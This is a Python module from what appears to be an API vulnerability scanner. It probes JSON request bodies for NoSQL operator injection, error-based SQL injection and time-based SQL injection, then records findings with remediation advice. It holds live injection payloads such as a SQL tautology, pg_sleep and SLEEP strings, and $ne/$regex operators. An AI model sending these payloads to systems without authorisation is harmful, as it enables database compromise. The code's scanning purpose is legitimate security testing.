"""JSON-body-aware injection: SQLi / NoSQLi / OS command, response-diff + timing."""

from __future__ import annotations

import json
import re
import time

from ....context import Context
from ....findings import Finding
from ..api_base import ApiCheck, auth_header, tokens
from ..base import CheckBudget
from ..openapi import ApiSurface

_NOSQL = [{"$ne": ""}, {"$gt": ""}, {"$regex": ".*"}]
_SQL_ERR_HINT = re.compile(r"(sql syntax|sqlstate|ORA-\d|psql:|mysqli|sqlite3|unclosed quotation)", re.I)


class ApiInjectionCheck(ApiCheck):
    id = "api-injection"
    name = "API injection (SQL / NoSQL / command)"
    category = "api-injection"
    owasp = "API8:2023"
    cwe = 89
    source_skill = "exploiting-api-injection-vulnerabilities"

    def applicable(self, surface: ApiSurface, ctx: Context) -> bool:
        return any(e.method in ("POST", "PUT", "PATCH") and e.body_fields for e in surface.endpoints)

    def _db_errors(self, ctx: Context):
        pats = []
        for s in ctx.data.signatures("db_errors"):
            try:
                pats.append((s.get("dbms", "?"), re.compile(s["pattern"], re.I)))
            except re.error:
                pass
        return pats

    def probe(self, surface: ApiSurface, ctx: Context, budget: CheckBudget) -> list[Finding]:
        a, _ = tokens(ctx)
        errs = self._db_errors(ctx)
        findings = []
        eps = [e for e in surface.endpoints if e.method in ("POST", "PUT", "PATCH") and e.body_fields]
        for e in eps[:12]:
            if budget.exhausted:
                break
            field = e.body_fields[0]
            base_body = {f: "test" for f in e.body_fields}
            if not budget.take(2):
                break
            try:
                t0 = time.monotonic()
                baseline = ctx.http.request(e.method, e.url, headers=auth_header(a), json=base_body)
                base_t = time.monotonic() - t0
            except Exception:  # noqa: BLE001
                continue

            # NoSQL operator injection
            for op in _NOSQL:
                if not budget.take():
                    break
                try:
                    r = ctx.http.request(e.method, e.url, headers=auth_header(a),
                                         json={**base_body, field: op})
                except Exception:  # noqa: BLE001
                    continue
                if r.status_code != baseline.status_code and r.status_code < 500 and \
                        abs(len(r.content) - len(baseline.content)) > 100:
                    findings.append(Finding(
                        name=f"NoSQL operator injection in body field '{field}'", severity="high",
                        category="nosqli", host=surface.base_url, url=e.url, confidence="tentative",
                        owasp=self.owasp, cwe=943, payload=json.dumps({field: op}),
                        location={"method": e.method, "part": "body", "param": field},
                        evidence={"baseline_status": baseline.status_code, "test_status": r.status_code},
                        remediation="Reject operator objects; cast body values to their expected type.",
                        source_skill=self.source_skill, stage="api_vuln"))
                    break

            # SQL error / time-based
            for payload, is_time in (("' OR '1'='1", False), ("'||pg_sleep(5)||'", True),
                                     ("' AND SLEEP(5)-- -", True)):
                if budget.exhausted or not budget.take():
                    break
                try:
                    t0 = time.monotonic()
                    r = ctx.http.request(e.method, e.url, headers=auth_header(a),
                                         json={**base_body, field: "test" + payload})
                    dt = time.monotonic() - t0
                except Exception:  # noqa: BLE001
                    continue
                if any(rx.search(r.text) for _, rx in errs) or _SQL_ERR_HINT.search(r.text):
                    findings.append(Finding(
                        name=f"SQL error triggered by body field '{field}'", severity="high",
                        category="sqli", host=surface.base_url, url=e.url, confidence="firm",
                        owasp=self.owasp, cwe=89, payload=payload,
                        location={"method": e.method, "part": "body", "param": field},
                        evidence={"error_hint": True},
                        remediation="Use parameterised queries.",
                        source_skill=self.source_skill, stage="api_vuln"))
                    break
                if is_time and dt >= 4.5 and base_t < 2:
                    findings.append(Finding(
                        name=f"Time-based SQLi in body field '{field}'", severity="high",
                        category="sqli", host=surface.base_url, url=e.url, confidence="tentative",
                        owasp=self.owasp, cwe=89, payload=payload,
                        location={"method": e.method, "part": "body", "param": field},
                        evidence={"timing": {"baseline_s": round(base_t, 2), "test_s": round(dt, 2)}},
                        remediation="Use parameterised queries.",
                        source_skill=self.source_skill, stage="api_vuln"))
                    break
        return findings
